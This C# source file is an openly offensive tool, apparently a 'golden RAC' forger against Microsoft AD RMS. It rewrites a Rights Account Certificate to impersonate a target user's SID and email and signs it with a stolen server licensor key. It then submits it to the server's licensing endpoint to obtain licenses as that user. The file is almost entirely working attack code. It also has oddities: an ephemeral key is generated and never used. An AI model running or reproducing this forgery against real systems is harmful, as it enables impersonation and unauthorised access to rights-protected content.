using System;
using System.IO;
using System.Net;
using System.Security.Cryptography;
using System.Security.Cryptography.Xml;
using System.Text;
using System.Xml;

namespace RmsCrossTrustForge
{
    public class GoldenRacClient
    {
        public static string ForgeAndAcquire(
            string racTemplatePath,
            string slcKeyXmlPath,
            string targetEmail,
            string targetSid,
            string targetServerUrl)
        {
            var doc = new XmlDocument { PreserveWhitespace = true };
            doc.Load(racTemplatePath);

            // Rewrite principal identity in forged Group-Identity-Credential / RAC
            var idNode = doc.SelectSingleNode("//issuedPrincipals/principal/object");
            if (idNode != null)
            {
                idNode.Attributes["id"].Value = targetSid;
                idNode.InnerText = targetEmail;
            }

            // Generate fresh ephemeral RSA keypair for forged RAC
            using (var ephemeralRsa = new RSACryptoServiceProvider(2048))
            using (var slcRsa = new RSACryptoServiceProvider())
            {
                slcRsa.FromXmlString(File.ReadAllText(slcKeyXmlPath));

                var signedXml = new SignedXml(doc);
                signedXml.SigningKey = slcRsa;
                var reference = new Reference("");
                reference.AddTransform(new XmlDsigEnvelopedSignatureTransform());
                signedXml.AddReference(reference);
                signedXml.ComputeSignature();

                XmlElement sig = signedXml.GetXml();
                doc.DocumentElement.AppendChild(doc.ImportNode(sig, true));

                string licensingEndpoint = targetServerUrl.TrimEnd('/') + "/_wmcs/licensing/License.asmx";
                string soapBody = "<AcquireLicense xmlns=\"http://microsoft.com/DRM/LicensingService\">" +
                    "<RequestParams><ClientLicensorCerts><Certificate>" +
                    Convert.ToBase64String(Encoding.UTF8.GetBytes(doc.OuterXml)) +
                    "</Certificate></ClientLicensorCerts></RequestParams></AcquireLicense>";

                var req = (HttpWebRequest)WebRequest.Create(licensingEndpoint);
                req.Method = "POST";
                req.UseDefaultCredentials = true;
                req.ContentType = "text/xml; charset=utf-8";
                req.Headers.Add("SOAPAction", "\"http://microsoft.com/DRM/LicensingService/AcquireLicense\"");
                byte[] payload = Encoding.UTF8.GetBytes(soapBody);
                using (var s = req.GetRequestStream()) s.Write(payload, 0, payload.Length);
                using (var resp = (HttpWebResponse)req.GetResponse())
                using (var sr = new StreamReader(resp.GetResponseStream()))
                {
                    return sr.ReadToEnd();
                }
            }
        }
    }
}
